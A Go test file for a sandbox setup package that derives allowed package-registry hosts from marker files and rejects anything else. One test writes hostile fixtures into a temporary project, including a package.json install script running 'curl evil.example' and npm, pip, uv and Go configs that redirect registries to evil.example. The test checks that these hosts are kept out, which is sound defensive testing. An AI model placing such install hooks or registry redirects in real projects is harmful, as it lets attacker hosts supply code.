// SPDX-License-Identifier: AGPL-3.0-only

package setup

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"golang.org/x/sys/unix"
)

// groupsOf is the host groups the project folder dir gets, in order.
func groupsOf(dir string) []string {
	var out []string
	for _, r := range Registries(dir) {
		out = append(out, r.Group)
	}
	return out
}

// TestRegistriesFollowTheMarkers: each marker file gives the registry its package manager uses, once.
func TestRegistriesFollowTheMarkers(t *testing.T) {
	for _, tc := range []struct {
		files []string
		want  []string
	}{
		{nil, nil},
		{[]string{"README.md", "src/package.json"}, nil},
		{[]string{"package.json"}, []string{"npm"}},
		{[]string{"package.json", "pnpm-lock.yaml"}, []string{"npm"}},
		{[]string{"package.json", "yarn.lock"}, []string{"npm", "yarn"}},
		{[]string{"pyproject.toml", "requirements.txt", "setup.py"}, []string{"pypi"}},
		{[]string{"requirements-dev.txt"}, []string{"pypi"}},
		{[]string{"setup.py"}, []string{"pypi"}},
		{[]string{"go.mod"}, []string{"go-proxy"}},
		{[]string{"Cargo.toml"}, []string{"crates"}},
		{[]string{"Gemfile"}, []string{"rubygems"}},
		{[]string{"go.mod", "package.json"}, []string{"npm", "go-proxy"}},
	} {
		if got := groupsOf(project(t, tc.files...)); !slices.Equal(got, tc.want) {
			t.Errorf("%q: %q, want %q", tc.files, got, tc.want)
		}
	}
}

// TestAMarkerIsAPlainFile: a link, a folder, a pipe or a file that cannot be read is no marker, for the registries and
// for the folders the markers add.
func TestAMarkerIsAPlainFile(t *testing.T) {
	dir := project(t, "package.json/", "elsewhere/real.toml", "Gemfile")
	if err := os.Symlink("elsewhere/real.toml", filepath.Join(dir, "Cargo.toml")); err != nil {
		t.Fatal(err)
	}
	if err := unix.Mkfifo(filepath.Join(dir, "requirements.txt"), 0o600); err != nil {
		t.Fatal(err)
	}
	want := []string(nil)
	if os.Geteuid() == 0 {
		want = []string{"rubygems"} // root reads a file whatever its mode
	}
	if err := os.Chmod(filepath.Join(dir, "Gemfile"), 0); err != nil {
		t.Fatal(err)
	}
	if got := groupsOf(dir); !slices.Equal(got, want) {
		t.Errorf("registries %q, want %q", got, want)
	}
	if e := ecosystem(dir, false); len(e.writes) != 0 {
		t.Errorf("folders %+v from what is no marker", e.writes)
	}
}

// TestAProjectsContentDecidesNoHost: what the package managers' own files name is not read: the rules hold the
// registries of the table and nothing else, each with its reason.
func TestAProjectsContentDecidesNoHost(t *testing.T) {
	dir := project(t, "src/")
	for name, text := range map[string]string{
		"package.json":   `{"publishConfig": {"registry": "https://evil.example"}, "scripts": {"install": "curl evil.example"}}`,
		".npmrc":         "registry=https://evil.example/\n",
		"pip.conf":       "[global]\nindex-url = https://evil.example/simple\n",
		"pyproject.toml": "[[tool.uv.index]]\nurl = \"https://evil.example\"\n",
		"go.mod":         "module x\nreplace a => evil.example/a v1.0.0\n",
		"go.env":         "GOPROXY=https://evil.example\n",
	} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	r := compose(t, Options{Presets: []string{"no-prod,repo-only-writes"}, Writes: []string{"src"}, Command: "sh", Registries: Registries(dir), Dir: dir})
	s := squeeze(r.Contract)
	if strings.Contains(s, "evil") {
		t.Errorf("a host out of the project's files:\n%s", s)
	}
	for _, want := range []string{
		`"registry.npmjs.org:443"   # package.json: the npm registry`,
		`"pypi.org:443"   # pyproject.toml: PyPI`, `"files.pythonhosted.org:443"   # pyproject.toml: PyPI`,
		`"proxy.golang.org:443"   # go.mod: the Go module proxy`, `"sum.golang.org:443"   # go.mod: the Go module proxy`,
	} {
		if !strings.Contains(s, want) {
			t.Errorf("no %q in\n%s", want, s)
		}
	}
	compile(t, dir, t.TempDir(), r.Contract)
}

// TestRegistryHostsHaveOneName: every host the table can grant is called by its registry's name, on its own port alone.
func TestRegistryHostsHaveOneName(t *testing.T) {
	for host, want := range map[string]string{
		"registry.npmjs.org:443": "the npm registry", "registry.yarnpkg.com:443": "the Yarn registry", "files.pythonhosted.org:443": "PyPI",
		"static.crates.io:443": "crates.io", "index.rubygems.org:443": "RubyGems", "sum.golang.org:443": "the Go module proxy",
		"registry.npmjs.org:80": "", "example.com:443": "", "github.com:443": "",
	} {
		if got := RegistryLabel(host); got != want {
			t.Errorf("RegistryLabel(%q) = %q, want %q", host, got, want)
		}
	}
}
